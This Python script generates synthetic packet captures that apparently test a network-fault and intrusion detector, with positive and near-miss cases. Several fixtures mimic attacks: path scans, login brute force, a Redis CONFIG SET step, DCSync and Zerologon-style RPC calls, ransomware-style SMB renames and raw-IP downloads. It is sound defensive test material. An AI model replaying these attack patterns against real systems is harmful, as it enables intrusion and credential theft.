"""Second part of the planted captures: local network, routers, balancers, firewalls, Windows, Linux, mail and the plant floor.
tests/captures/<signature>[--variant].pcap must trigger <signature>. tests/near/<signature>[+<signature>]--<why>.pcap must not. Called by tests/plant.py."""

import os, sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', 'examples'))
from gen import *
import gen
from scapy.contrib import eigrp as EG, isis as II, lacp as LA, cdp as CD, dtp as DT, igmp as IG  # noqa: F401 (the import teaches Scapy to read them)

random.seed(11)
HERE = os.path.dirname(os.path.abspath(__file__))
D, NEAR = (os.path.join(HERE, x, '') for x in ('captures', 'near'))
[os.makedirs(x, exist_ok=True) for x in (D, NEAR)]
C, S, S2, B = '192.168.10.21', '10.20.0.80', '10.20.0.81', 'ff:ff:ff:ff:ff:ff'
E1, E2, E3 = '198.51.100.77', '203.0.113.77', '203.0.113.78'
P2 = lambda n: struct.pack('>H', n)
P4 = lambda n: struct.pack('>I', n)
L2, L4 = (lambda n: struct.pack('<H', n)), (lambda n: struct.pack('<I', n))
ipb = lambda a: bytes(map(int, a.split('.')))
mb = lambda m: bytes.fromhex(m.replace(':', ''))


def end(t=30):  # ends the capture away from the fault, with healthy traffic
    for k in range(4):
        f = Tcp(t + k, '192.168.10.99', '10.20.9.9', 443, 0.004).open()
        f.req(pad(300), pad(500), 0.01)
        f.close()


def case(n, snap=1600, fin=30):
    end(fin)
    save(D + n + '.pcap', snap=snap)


def near(n, snap=1600, fin=30):
    end(fin)
    save(NEAR + n + '.pcap', snap=snap)


def conv(
    t, port, msgs, c=C, s=S, close=1, f=None
):  # msgs: (direction, bytes) over TCP. close: 1 by the client, 2 by the server, 0 stays open
    f = f or Tcp(t, c, s, port, 0.004).open()
    for w, b in msgs:
        for i in range(0, len(b), 1448):
            f.send(w, b[i : i + 1448])
            f.t += 0.0004
        f.t += 0.01
        f.ackit(1 - w)
        f.t += 0.005
    if close == 1:
        f.close()
    if close == 2:
        f.raw(1, 'FA')
        f.q[1] += 1
        f.t += 0.001
        f.raw(0, 'FA')
        f.q[0] += 1
        f.t += 0.004
        f.raw(1, 'A')
    return f


def udp(t, a, b, sp, dp, data):
    put(t, ip(a, b) / UDP(sport=sp, dport=dp) / Raw(data))


def rr(
    url, st=200, hd='', body=b'ok', me='GET', host='app.example.local', ua='', rh='', data=b''
):  # one question and its answer, HTTP/1.1
    q = (
        '%s %s HTTP/1.1\r\nHost: %s\r\n%s%s%s\r\n'
        % (
            me,
            url,
            host,
            'User-Agent: %s\r\n' % ua if ua else '',
            rh,
            'Content-Length: %d\r\n' % len(data) if data else '',
        )
    ).encode() + data
    return [(0, q), (1, ('HTTP/1.1 %d X\r\n%sContent-Length: %d\r\n\r\n' % (st, hd, len(body))).encode() + body)]


def web(t, *a, port=80, c=C, s=S, **k):
    return conv(t, port, rr(*a, **k), c, s)


def hel(sni):
    return hello(sni)


rnd = lambda n: bytes(0x80 | random.getrandbits(7) for _ in range(n))


# ---- connection and balancer ----
def cut(why):
    f = Tcp(1, C, S, 8080).open()
    f.req(b'GET / HTTP/1.1\r\nHost: a\r\n\r\n', b'HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n')
    f.raw(1, 'RA', why)


cut(b'BIG-IP: [0x2c1e5f3:4112] No local listener')
case('rst-why')
cut(bytes(range(1, 30)))
near('rst-why--bytes-without-a-text')
f = Tcp(1, C, S, 8080)
f.raw(0, 'S')
f.t += 0.004
f.raw(1, 'A', ack=f.q[0] - 90000)
f.t += 0.001
f.raw(0, 'R', seq=f.q[0] - 90000)
f.t += 1
f.open()
f.req(pad(99), pad(99))
f.close()
case('tcp-reuse')
f = Tcp(1, C, S, 8080).open()
f.req(pad(99), pad(99))
f.raw(1, 'A')
f.close()
near('tcp-reuse--ordinary-ack')


def full(n, late):
    for k in range(n):
        f = Tcp(1 + k, C, S, 8081)
        s0, s1 = f.q
        f.open()
        s = f.q[0]
        f.send(0, b'ping')
        if late:
            [f.raw(0, 'PA', b'ping', seq=s, t=f.t + d) for d in (0.3, 0.9, 2.1)]
            [f.raw(1, 'SA', seq=s1, ack=s, t=f.t + d) for d in (1, 3)]
        else:
            f.raw(1, 'SA', seq=s1, ack=s, t=f.t + 0.01)
            f.t += 0.05
            f.raw(0, 'PA', b'ping', seq=s)
            f.t += 0.01
            f.send(1, pad(200))
            f.ackit(0)
            f.close()


full(4, 1)
case('tcp-backlog')
full(4, 0)
near('tcp-backlog--one-confirmation-lost')


def dsr(good):
    for k in range(3):
        f = Tcp(1 + k, C, S, 8443)
        f.raw(0, 'S')
        g = Tcp(1.004 + k, C, S2, 8443)
        g.cp = f.cp
        n = f.q[0] + 1
        if good:
            g.raw(1, 'SA', ack=n + 77777)
            g.raw(0, 'R', t=g.t + 0.001)
        else:
            g.raw(1, 'SA', ack=n)
            g.raw(0, 'R', seq=n, t=g.t + 0.001)
        f.raw(0, 'S', t=2 + k)
        g.raw(1, 'SA', ack=n + (77777 if good else 0), seq=g.q[1], t=2.004 + k)


dsr(0)
case('dsr-src')
dsr(1)
near('dsr-src--answer-to-something-else')
VIP = '192.168.10.80'
LB, RS = '02:42:c0:a8:0a:50', '02:42:c0:a8:0a:51'
arp = lambda t, m, a, to=C: put(t, Ether(src=m, dst=mac(to)) / ARP(op=2, hwsrc=m, psrc=a, hwdst=mac(to), pdst=to))
for k in range(3):
    arp(1 + k * 5, LB, VIP)
    arp(1.001 + k * 5, RS, VIP)
arp(2, RS, '192.168.10.81')
f = Tcp(3, C, VIP, 80).open()
f.req(pad(99), pad(99))
f.close()
case('dsr-arp')
arp(1, LB, VIP)
arp(4, LB, VIP)
arp(8, RS, VIP)
arp(12, RS, VIP)
f = Tcp(3, C, VIP, 80).open()
f.req(pad(99), pad(99))
f.close()
near('dsr-arp--address-moved-once')


def lbcap(back):  # captured at the balancer: each packet to the virtual address comes in and goes out again to a server
    for k in range(4):
        f = Tcp(1 + k, C, VIP, 80)
        n = len(gen.OUT)
        f.open()
        f.req(b'GET / HTTP/1.1\r\nHost: a\r\n\r\n', pad(900))
        f.close()
        o = gen.OUT[n:]
        del gen.OUT[n:]
        real = mb(RS) if k % 2 else mb('02:42:c0:a8:0a:52')
        for t, b, l in o:
            if b[30:34] == ipb(VIP):
                gen.OUT += [(t, mb(LB) + b[6:], l), (t + 0.0001, real + mb(LB) + b[12:], l)]
            elif back:
                gen.OUT += [(t, mb(LB) + real + b[12:], l), (t + 0.0001, b[:6] + mb(LB) + b[12:], l)]


lbcap(0)
case('dsr-on')
lbcap(0)
near('tcp-timeout+tcp-host+tcp-half+app-none+cap-oneway+cap-dup--direct-return-is-not-a-failure')
lbcap(1)
near('dsr-on--answers-come-back-through-the-balancer')


def probe(st, gaps):
    t = 1
    for g in gaps:
        web(t, '/health', st, s=S2, port=8080, c='10.20.0.5')
        t += g


probe(503, [5] * 9)
case('lb-probe', fin=60)
probe(200, [5] * 9)
near('lb-probe--healthy', fin=60)
probe(503, [1, 9, 3, 20, 2, 14, 6, 1, 8])
near('lb-probe--person-insisting', fin=80)
web(1, '/', 200, 'Set-Cookie: BIGipServerpool_app=%d.36895.0000; path=/\r\n' % struct.unpack('<I', ipb(S2))[0])
case('lb-cookie')
web(1, '/', 200, 'Set-Cookie: BIGipServerpool_app=!Zk9pLq2xVb7mD0cR5tYh3w==; path=/\r\n')
near('lb-cookie--encrypted')

# ---- firewalls ----
H = 'Content-Type: text/html\r\n'
web(
    1,
    '/login?u=a',
    200,
    H,
    b'<html><head><title>Request Rejected</title></head><body>The requested URL was rejected. Please consult with your administrator.<br><br>Your support ID is: 4824615790236174902<br></body></html>',
)
case('waf-block')
web(1, '/x', 403, H, b'<h1>Web Page Blocked</h1><p>Access denied by category. Powered by FortiGate</p>')
case('waf-block--fortigate')
web(1, '/admin', 403, H, b'<h1>Forbidden</h1>Ask the owner of the application.')
web(2, '/blog/firewalls', 200, H, b'<p>How we blocked an attack with Fortinet and Palo Alto Networks.</p>')
near('waf-block+fw-id--application-refuses-and-a-text-about-firewalls')
FW = '192.168.10.1'
LOGS = {
    'fortigate': '<189>date=2026-12-22 time=10:00:0%d devname="FG100" devid="FG100ETK0000001" logid="0000000013" type="traffic" subtype="forward" level="notice" srcip=192.168.10.21 srcport=50000 srcintf="lan" dstip=10.20.0.80 dstport=5432 dstintf="dmz" policyid=12 action="deny" service="PGSQL"',
    'asa': '<164>Dec 22 2026 10:00:0%d asa1 : %%ASA-4-106023: Deny tcp src inside:192.168.10.21/50000 dst dmz:10.20.0.80/5432 by access-group "INSIDE_IN" [0x0, 0x0]',
    'ios': '<190>1%d: *Dec 22 10:00:01.123: %%SEC-6-IPACCESSLOGP: list 101 denied tcp 192.168.10.21(50000) -> 10.20.0.80(5432), 1 packet',
    'paloalto': '<14>Dec 22 10:00:0%d pa1 1,2026/12/22 10:00:01,007000000000001,TRAFFIC,deny,2560,2026/12/22 10:00:01,192.168.10.21,10.20.0.80,0.0.0.0,0.0.0.0,Block DB,,,not-applicable,vsys1,trust,dmz,ethernet1/1,ethernet1/2,Forward,2026/12/22 10:00:01,0,1,50000,5432,0,0,0x0,tcp,deny,74,74,0',
    'pfsense': '<134>Dec 22 10:00:0%d filterlog[4411]: 5,,,1000000103,igb1,match,block,in,4,0x0,,64,1234,0,DF,6,tcp,60,192.168.10.21,10.20.0.80,50000,5432,0,S,12345,,64240,,mss',
    'iptables': '<4>Dec 22 10:00:0%d gw kernel: [FW-DROP] IN=eth1 OUT=eth2 MAC=02:42 SRC=192.168.10.21 DST=10.20.0.80 LEN=60 TTL=63 ID=1 DF PROTO=TCP SPT=50000 DPT=5432 WINDOW=64240 SYN',
    'checkpoint': '<134>1 2026-12-22T10:00:0%dZ gw CheckPoint 1 - [action:"Drop"; src:"192.168.10.21"; dst:"10.20.0.80"; proto:"6"; service:"5432"; rule:"14"; rule_name:"Cleanup"; product:"VPN-1 & FireWall-1"]',
}


def logs(txt, fail=1):
    f = Tcp(1, C, S, 5432)
    [f.raw(0, 'S', t=1 + d) for d in (0, 1, 3)] if fail else f.open().req(pad(99), pad(99))
    [udp(1.01 + k, FW, '192.168.10.9', 514, 514, (txt % k).encode()) for k in range(2)]


for k, v in LOGS.items():
    logs(v)
    case('fw-log' if k == 'fortigate' else 'fw-log--' + k)
logs(LOGS['fortigate'].replace('action="deny"', 'action="accept"'), 0)
logs(LOGS['asa'].replace('106023: Deny tcp src', '302013: Built tcp from'), 0)
near('fw-log+fw-id--allowed')
hb = lambda t, m: put(t, Ether(src=m, dst=B, type=0x8890) / Raw(b'\x52\2\0\0' + b'\0' * 60))
for k in range(20):
    hb(1 + k, '00:09:0f:09:00:01')
case('fw-ha')
[hb(1 + k + j * 0.3, '00:09:0f:09:00:0%d' % (j + 1)) for k in range(20) for j in (0, 1)]
near('fw-ha--both-alive')
[hb(1 + k + j * 0.3, '00:09:0f:09:00:0%d' % (j + 1)) for k in range(20) for j in (0, 1)]
case('fw-id')
dl = lambda t, b: bytes([t]) + (bytes([len(b)]) if len(b) < 128 else b'\x82' + P2(len(b))) + b


def cert(name, org, cn):
    dn = lambda *a: dl(0x30, b''.join(dl(0x31, dl(0x30, b'\6\3\x55\4' + o + dl(0x0C, x))) for o, x in a))
    alg = dl(0x30, b'\6\x09\x2a\x86\x48\x86\xf7\x0d\1\1\x0b\5\0')
    ext = dl(0xA3, dl(0x30, dl(0x30, b'\6\3\x55\x1d\x11' + dl(4, dl(0x30, dl(0x82, name))))))
    tbs = dl(
        0x30,
        b'\xa0\3\2\1\2\2\1\7'
        + alg
        + dn((b'\x0a', org), (b'\3', cn))
        + b'\x30\x1e\x17\x0d250101000000Z\x17\x0d350101000000Z'
        + dn((b'\3', name))
        + dl(0x30, alg + dl(3, b'\0' * 40))
        + ext,
    )
    der = dl(0x30, tbs + alg + dl(3, b'\0' * 40))
    b = P4(len(der) + 3)[1:] + P4(len(der))[1:] + der
    h = b'\x0b' + P4(len(b))[1:] + b
    return b'\x16\3\3' + P2(len(h)) + h


def tls(t, name, org, cn, s=E1):
    conv(t, 443, [(0, hel(name)), (1, shello() + cert(name.encode(), org, cn)), (0, pad(200)), (1, pad(300))], s=s)


tls(1, 'www.example.com', b'Fortinet', b'FG100ETK0000001')
tls(2, 'mail.example.org', b'Fortinet', b'FG100ETK0000001')
case('tls-inspect')
tls(1, 'www.example.com', b'Example Trust', b'Example Trust CA 3')
tls(2, 'support.fortinet.com', b'Fortinet', b'Fortinet Public CA')
near('tls-inspect--public-authority-and-the-site-of-the-maker')


# ---- web ----
def many(paths, st, ok=0, **k):
    m = []
    [m.extend(rr(p, st, **k)) for p in paths]
    [m.extend(rr('/index%d.html' % i, 200)) for i in range(ok)]
    for i in range(0, len(m), 20):
        conv(1 + i * 0.05, 80, m[i : i + 20])


many(
    [
        '/%s' % w
        for w in 'admin backup old test dev api git svn config wp-admin phpmyadmin console manager status debug private tmp logs db sql dump users login2 panel cms shell cgi-bin upload files data export report secret'.split()
    ],
    404,
    2,
)
case('web-scan')
many(['/logo%d.png' % (k % 4) for k in range(36)], 404)
near('web-scan--four-broken-pictures')


def logins(sts):
    [web(1 + k * 0.4, '/login', s, me='POST', data=b'user=ana&x=1') for k, s in enumerate(sts)]


logins([401] * 14)
case('web-brute')
logins([401] * 3 + [200])
near('web-brute--three-tries-and-in')
[
    web(1 + k * 0.4, '/share', 401 if k % 2 == 0 else 200, rh='' if k % 2 == 0 else 'Authorization: Negotiate YII=\r\n')
    for k in range(30)
]
near('web-brute+http-auth--windows-login-that-works')
web(
    1,
    '/.env',
    200,
    'Content-Type: text/plain\r\n',
    b'APP_ENV=production\nAPP_KEY=base64:c3ludGV0aWMta2V5\nDB_PASSWORD=synthetic\n',
)
case('web-leak')
web(1, '/docs/env', 200, H, b'<pre>\nAPP_KEY=put-your-key-here\n</pre>')
web(2, '/.env', 404, 'Content-Type: text/plain\r\n', b'APP_KEY=no')
near('web-leak--manual-page-and-404')
GOODK = [
    'curve25519-sha256',
    'ssh-ed25519',
    'chacha20-poly1305@openssh.com',
    'chacha20-poly1305@openssh.com',
    'hmac-sha2-256',
    'hmac-sha2-256',
    'none',
    'none',
    '',
    '',
]


def kex(L):
    b = b'\x14' + b'\1' * 16 + b''.join(P4(len(x)) + x.encode() for x in L) + b'\0' * 5
    n = 8 - (len(b) + 5) % 8 + (8 if 8 - (len(b) + 5) % 8 < 4 else 0)
    return P4(len(b) + n + 1) + bytes([n]) + b + b'\0' * n


def ssh(a, b, t=1):
    conv(t, 22, [(1, b'SSH-2.0-OpenSSH_9.6\r\n'), (0, b'SSH-2.0-OpenSSH_9.9\r\n'), (0, kex(a)), (1, kex(b))])


mix = lambda **k: [k.get('k%d' % i, v) for i, v in enumerate(GOODK)]
ssh(GOODK, mix(k0='diffie-hellman-group1-sha1,diffie-hellman-group14-sha1'))
case('ssh-alg')
ssh(GOODK, mix(k0='diffie-hellman-group1-sha1,curve25519-sha256', k4='hmac-md5'))
near('ssh-alg+ssh-weak--weak-offered-but-not-used')
old = mix(k2='aes128-cbc,3des-cbc', k3='aes128-cbc,3des-cbc', k4='hmac-md5', k5='hmac-md5')
ssh(old, old)
case('ssh-weak')


def bye(n, by):
    for k in range(n):
        conv(1 + k, 22, [], close=by)


bye(3, 2)
case('ssh-drop')
bye(3, 1)
near('ssh-drop--the-client-hangs-up')
sl = lambda t, x: udp(t, '192.168.10.2', '192.168.10.9', 514, 514, x)
sl(1, b'<187>45: *Dec 22 10:00:01.123: %LINK-3-UPDOWN: Interface GigabitEthernet0/1, changed state to down')
case('syslog-err')
sl(1, b'<189>46: *Dec 22 10:00:01.123: %SYS-5-CONFIG_I: Configured from console by admin')
near('syslog-err--notice')
RD = lambda b: conv(1, 6379, b)
RD([(0, b'*4\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$3\r\ndir\r\n$4\r\n/tmp\r\n'), (1, b'+OK\r\n')])
case('svc-open')
RD(
    [
        (0, b'*2\r\n$4\r\nAUTH\r\n$9\r\nsynthetic\r\n'),
        (1, b'+OK\r\n'),
        (0, b'*1\r\n$4\r\nINFO\r\n'),
        (1, b'$20\r\nredis_version:7.2.1\r\n'),
    ]
)
near('svc-open--redis-with-login')
RD([(0, b'*2\r\n$3\r\nGET\r\n$4\r\ncart\r\n'), (1, b'$2\r\nok\r\n')])
near('svc-open--application-and-its-cache')
web(1, '/containers/json', 200, port=2375, body=b'[]')
case('svc-open--docker')
web(1, '/_cluster/health', 200, port=9200, rh='Authorization: Basic c3ludGV0aWM6c3ludGV0aWM=\r\n')
near('svc-open--elasticsearch-with-login')

# ---- mail ----
SM = lambda s, m: conv(1, 25 if s == 'smtp' else 110, m, s=E1)
AU = [(1, b'220 mx.example.net ESMTP\r\n'), (0, b'EHLO pc\r\n'), (1, b'250-mx.example.net\r\n250 AUTH LOGIN PLAIN\r\n')]
SM(
    'smtp',
    AU
    + [
        (0, b'AUTH LOGIN\r\n'),
        (1, b'334 VXNlcm5hbWU6\r\n'),
        (0, b'c3ludGV0aWM=\r\n'),
        (1, b'334 UGFzc3dvcmQ6\r\n'),
        (0, b'c3ludGV0aWM=\r\n'),
        (1, b'235 2.7.0 Accepted\r\n'),
    ],
)
case('clear-mail')
SM('pop', [(1, b'+OK ready\r\n'), (0, b'USER ana\r\n'), (1, b'+OK\r\n'), (0, b'PASS synthetic\r\n'), (1, b'+OK\r\n')])
case('clear-mail--pop3')
SM(
    'smtp',
    AU[:2]
    + [
        (1, b'250-mx.example.net\r\n250 STARTTLS\r\n'),
        (0, b'STARTTLS\r\n'),
        (1, b'220 go\r\n'),
        (0, hel('mx.example.net')),
        (1, shello()),
    ],
)
near('clear-mail--starttls')


def fan(n, relay):
    [
        conv(1 + k * 0.3, 25, [(1, b'220 mx\r\n'), (0, b'EHLO x\r\n'), (1, b'250 ok\r\n')], s='203.0.113.%d' % (20 + k))
        for k in range(n)
    ]
    if relay:
        conv(9, 25, [(1, b'220 us\r\n'), (0, b'EHLO y\r\n'), (1, b'250 ok\r\n')], c='192.168.10.33', s=C)


fan(10, 0)
case('mail-fan')
fan(10, 1)
near('mail-fan--the-mail-server')

# ---- files ----
tf = lambda ok: (
    udp(1, C, S, 50111, 69, b'\0\1SEP001122334455.cnf.xml\0octet\0'),
    udp(1.01, S, C, 50222, 50111, b'\0\3\0\1' + b'x' * 100 if ok else b'\0\5\0\1File not found\0'),
    ok and udp(1.02, C, S, 50111, 50222, b'\0\4\0\1'),
)
tf(0)
case('tftp-err')
tf(1)
near('tftp-err+udp-none--delivered-from-another-port')
rpc = lambda x, prog, ver, proc, body: P4(x) + P4(0) + P4(2) + P4(prog) + P4(ver) + P4(proc) + b'\0' * 16 + body
rsp = lambda x, body: P4(x) + P4(1) + b'\0' * 16 + body
gp = lambda port: (
    udp(1, C, S, 900, 111, rpc(7, 100000, 2, 3, P4(100005) + P4(3) + P4(17) + P4(0))),
    udp(1.01, S, C, 111, 900, rsp(7, P4(port))),
)
gp(0)
case('rpc-port')
gp(20048)
near('rpc-port--registered')
mt = lambda st: (
    udp(1, C, S, 901, 20048, rpc(8, 100005, 3, 1, P4(12) + b'/srv/reports')),
    udp(1.01, S, C, 20048, 901, rsp(8, P4(st) + (b'' if st else P4(8) + b'\1' * 8 + P4(1) + P4(1)))),
)
mt(13)
case('nfs-mount')
mt(0)
near('nfs-mount--mounted')
tac = lambda ans: [
    conv(
        1 + k,
        49,
        [(0, b'\xc0\1\1\0' + P4(77 + k) + P4(30) + rnd(30))]
        + ([(1, b'\xc0\1\2\0' + P4(77 + k) + P4(16) + rnd(16))] if ans else []),
        close=2,
    )
    for k in range(2)
]
tac(0)
case('tacacs-drop')
tac(1)
near('tacacs-drop--answers')


# ---- Windows ----
def sm(cmd, rsp, body, st=0, mid=1, sess=9):
    b = (
        b'\xfeSMB@\0\0\0'
        + L4(st)
        + L2(cmd)
        + b'\1\0'
        + L4(1 if rsp else 0)
        + L4(0)
        + struct.pack('<Q', mid)
        + L4(0)
        + L4(1)
        + struct.pack('<Q', sess)
        + b'\0' * 16
        + body
    )
    return b'\0' + P4(len(b))[1:] + b


nego = lambda mode: [
    (0, sm(0, 0, b'\x24\0\1\0\1\0\0\0\x7f\0\0\0' + b'\7' * 16 + b'\0' * 8 + L2(0x0302))),
    (1, sm(0, 1, L2(65) + L2(mode) + L2(0x0302) + b'\0\0' + b'\6' * 16 + b'\0' * 40)),
]
nt = lambda u: (
    lambda n: (
        b'NTLMSSP\0\3\0\0\0'
        + struct.pack('<HHI', 24, 24, 88 + len(n))
        + struct.pack('<HHI', 150, 150, 112 + len(n))
        + struct.pack('<HHI', 0, 0, 88)
        + struct.pack('<HHI', len(n), len(n), 88)
        + struct.pack('<HHI', 0, 0, 88) * 2
        + b'\1\2\x88\xa2'
        + b'\0' * 24
        + n
        + b'\x5a' * 174
    )
)(u.encode('utf-16le'))
setup = lambda fl, u='ana': [
    (0, sm(1, 0, b'\x19\0\0\1' + b'\0' * 8 + L2(88) + L2(len(nt(u))) + b'\0' * 8 + nt(u))),
    (1, sm(1, 1, L2(9) + L2(fl) + L2(72) + L2(0))),
]
conv(1, 445, nego(3) + setup(1))
case('smb-guest')
conv(1, 445, nego(3) + setup(0))
near('smb-guest+smb-nosign+smb1--signed-login')
conv(1, 445, nego(1) + setup(0))
case('smb-nosign')


def g2b(g):
    a = g.split('-')
    return L4(int(a[0], 16)) + L2(int(a[1], 16)) + L2(int(a[2], 16)) + bytes.fromhex(a[3] + a[4])


UUID = dict(
    winreg='338cd001-2244-31f1-aaaa-900038001003',
    samr='12345778-1234-abcd-ef00-0123456789ac',
    drsuapi='e3514235-4b06-11d1-ab04-00c04fc2dcd2',
    wmi='9556dc99-828c-11cf-a37e-00aa003240c7',
    svcctl='367abb81-9844-35f1-ad32-98f038001003',
    task='86d35949-83c9-4044-b424-db363231fd0c',
    efs='c681d488-d850-11d0-8c52-00c04fd90f7e',
    spool='12345678-1234-abcd-ef00-0123456789ab',
    nlog='12345678-1234-abcd-ef00-01234567cffb',
)


def pdu(t, body, cid):
    return bytes([5, 0, t, 3, 16, 0, 0, 0]) + L2(16 + len(body)) + L2(0) + L4(cid) + body


def dcom(t, i, ops, c=C, s=S, port=49667):
    conv(
        t,
        port,
        [
            (
                0,
                pdu(
                    11,
                    L2(4280) * 2
                    + L4(0)
                    + b'\1\0\0\0'
                    + L2(0)
                    + b'\1\0'
                    + g2b(UUID[i])
                    + L4(dict(drsuapi=4, svcctl=2, wmi=0).get(i, 1))
                    + g2b('8a885d04-1ceb-11c9-9fe8-08002b104860')
                    + L4(2),
                    1,
                ),
            ),
            (
                1,
                pdu(
                    12,
                    L2(4280) * 2
                    + L4(1)
                    + L2(4)
                    + b'135\0'
                    + b'\0\0'
                    + b'\1\0\0\0'
                    + b'\0\0\0\0'
                    + g2b('8a885d04-1ceb-11c9-9fe8-08002b104860')
                    + L4(2),
                    1,
                ),
            ),
        ]
        + [
            m
            for k, o in enumerate(ops)
            for m in (
                (
                    0,
                    pdu(
                        0,
                        L4(40)
                        + L2(0)
                        + L2(o if isinstance(o, int) else o[0])
                        + (b'\0' * 40 if isinstance(o, int) else o[1]),
                        2 + k,
                    ),
                ),
                (1, pdu(2, L4(8) + L2(0) + b'\0\0' + b'\0' * 8, 2 + k)),
            )
        ],
        c,
        s,
    )


def kdc(s, c='192.168.10.44'):
    udp(0.5, c, s, 50001, 88, b'\x6a\x3a' + b'\0' * 58)
    udp(0.51, s, c, 88, 50001, b'\x6b\x3a' + b'\0' * 58)


DC2 = '10.20.0.11'
kdc(S)
dcom(1, 'drsuapi', [0, 3])
case('ad-dcsync')
kdc(S)
kdc(DC2)
dcom(1, 'drsuapi', [0, 3], DC2)
dcom(2, 'drsuapi', [0, 12, 1])
near('ad-dcsync--between-controllers-and-a-name-lookup')
for i, op, no, sig, why in (
    ('wmi', 24, 20, 'wmi-exec', 'only-reads'),
    ('svcctl', 12, 16, 'win-svc', 'opens-and-reads-a-service'),
    ('task', 1, 13, 'win-task', 'lists-the-tasks'),
):
    dcom(1, i, [op])
    case(sig)
    dcom(1, i, [no, no])
    near(sig + '--' + why)
kdc(S)
dcom(1, 'efs', [0])
case('win-coerce')
kdc(DC2)
dcom(1, 'spool', [65, 1])
near('win-coerce--printer-of-an-ordinary-server')
[dcom(1 + k * 0.3, 'nlog', [4, 26] * 10) for k in range(8)]
case('zerologon')
dcom(1, 'nlog', [4, 26])
near('zerologon--one-login')
ps = lambda q: web(1, '/wsman' + q, 200, port=5985, me='POST', rh='Authorization: Kerberos YII=\r\n', data=b'x' * 50)
ps('?PSVersion=5.1.20348.2849')
case('winrm-ps')
ps('')
near('winrm-ps--remote-management-without-powershell')
web(1, '/certsrv/', 200)
web(2, '/certsrv/certfnsh.asp', 200, me='POST', data=b'Mode=newreq')
case('adcs-web')
web(1, '/certsrvice/list', 200)
near('adcs-web--another-page')
ren = lambda n, ext: conv(
    1,
    445,
    nego(3)
    + [
        (
            0,
            sm(
                17,
                0,
                (
                    lambda u: (
                        b'\x21\0\1\x0a'
                        + L4(20 + len(u))
                        + L2(96)
                        + b'\0\0'
                        + L4(0)
                        + b'\5' * 16
                        + b'\0' * 16
                        + L4(len(u))
                        + u
                    )
                )(('finance\\report%03d.xlsx%s' % (k, ext)).encode('utf-16le')),
                mid=5 + k,
            ),
        )
        for k in range(n)
    ],
)
ren(30, '.lk7qz')
case('smb-ransom')
ren(30, '.bak')
near('smb-ransom--backup-copies')
ren(5, '.lk7qz')
near('smb-ransom--five-files')
conv(1, 445, nego(1) + [(1, pad(1400))] * 4, s=E1)
case('smb-out')
conv(1, 445, nego(3) + [(1, pad(1400))] * 4)
f = Tcp(3, C, E1, 445)
[f.raw(0, 'S', t=3 + d) for d in (0, 1, 3)]
near('smb-out--inside-and-blocked-at-the-border')

# ---- habits of malicious programs ----
PNG = 'Content-Type: image/png\r\n'
web(1, '/img/logo.png', 200, PNG, rnd(1200), s=E1, host='cdn.example.net')
case('odd-file')
web(1, '/img/logo.png', 200, PNG, b'\x89PNG\r\n\x1a\n' + rnd(1200), s=E1, host='cdn.example.net')
web(2, '/a.png', 200, PNG, b'RIFF\0\0\0\0WEBPVP8 ' + rnd(300), s=E1, host='cdn.example.net')
near('odd-file--real-pictures')
upl = lambda s, port, n=130: conv(1, port, [(0, pad(1400)) for _ in range(n)] + [(1, pad(100))], s=s)
upl(E1, 7788)
case('odd-up', snap=200)
dns(0.5, C, '192.168.10.2', 'up.example.net', E1)
upl(E1, 7788)
near('odd-up--address-with-a-name', snap=200)
upl(S, 7788)
near('odd-up--inside', snap=200)
web(1, '/a/setup.dat', 200, 'Content-Type: text/html\r\n', b'<html>' + b'x' * 70000, s=E1, host=E1)
case('raw-ip', snap=300)
web(1, '/a/setup.dat', 200, 'Content-Type: text/html\r\n', b'<html>' + b'x' * 70000, s=E1, host='dl.example.net')
near('raw-ip--by-name', snap=300)
PSU = 'Mozilla/5.0 (Windows NT 10.0; en-US) WindowsPowerShell/5.1.20348.558'
web(1, '/a.txt', 200, s=E1, host='dl.example.net', ua=PSU)
case('agent-odd')
web(1, '/a.txt', 200, ua=PSU)
web(2, '/a.txt', 200, s=E1, host='dl.example.net', ua='Mozilla/5.0 (Windows NT 10.0; Win64; x64) Firefox/140.0')
near('agent-odd--inside-and-a-browser')

# ---- DNS ----
N1, N2 = '192.168.10.2', '192.168.10.3'


def q(
    t,
    name,
    ty='A',
    c=C,
    s=N1,
    sp=None,
    rt=0.004,
    an=None,
    opt=None,
    ro=None,
    rcode=0,
    silent=0,
    op=0,
    cd=0,
    ns=None,
    tcp=0,
):  # opt: with EDNS. ro: options of the answer
    i = random.randrange(65536)
    sp = sp or random.randint(50000, 64000)
    e = lambda o: DNSRROPT(rclass=1232, z=0, rdata=o) if o is not None else None
    Q = DNSQR(qname=name, qtype=ty)
    a = DNS(id=i, rd=1, cd=cd, opcode=op, qd=Q, ar=e([] if opt else None))
    r = DNS(
        id=i,
        qr=1,
        rd=1,
        ra=1,
        cd=cd,
        opcode=op,
        rcode=rcode,
        qd=Q,
        an=an,
        ar=e(ro if ro is not None else [] if opt == 2 else None),
    )
    if tcp:
        w = lambda x: P2(len(bytes(x))) + bytes(x)
        conv(t, 53, [(0, w(a)), (1, w(r))], c, s)
        return
    put(t, ip(c, s) / UDP(sport=sp, dport=53) / a)
    silent or put(t + rt, ip(s, c) / UDP(sport=53, dport=sp) / r)


rec = lambda n, a, ty='A', ttl=300: DNSRR(rrname=n, type=ty, rdata=a, ttl=ttl)
q(1, 'old.example.com', an=rec('old.example.com', 'gone.example.net', 'CNAME'), rcode=3)
case('dns-cname')
q(1, 'www.example.com', an=[rec('www.example.com', 'cdn.example.net', 'CNAME'), rec('cdn.example.net', E1)])
near('dns-cname--alias-with-address')
[q(1 + k, 'app.example.local', an=rec('app.example.local', S, ttl=0)) for k in range(14)]
case('dns-ttl')
[q(1 + k, 'app.example.local', an=rec('app.example.local', S, ttl=60)) for k in range(14)]
[q(1.5 + k, 'one.example.local', an=rec('one.example.local', S, ttl=0)) for k in range(4)]
near('dns-ttl--normal-life-and-few-questions')
for k in range(2):
    q(1 + k, 'h%d.example.com' % k, opt=1, rcode=1)
    q(1.1 + k, 'h%d.example.com' % k, an=rec('h%d.example.com' % k, S))
case('dns-edns')
[q(1 + k, 'm%d.example.com' % k, opt=1, silent=1) for k in range(2)]
[q(5 + k, 'm%d.example.com' % k, an=rec('m%d.example.com' % k, S)) for k in range(2)]
case('dns-edns--no-answer')
q(1, 'h.example.com', opt=2, an=rec('h.example.com', S))
q(2, 'h.example.com', an=rec('h.example.com', S))
near('dns-edns--accepts-both')
ede = lambda c, x=b'': [EDNS0TLV(optcode=15, optdata=P2(c) + x)]
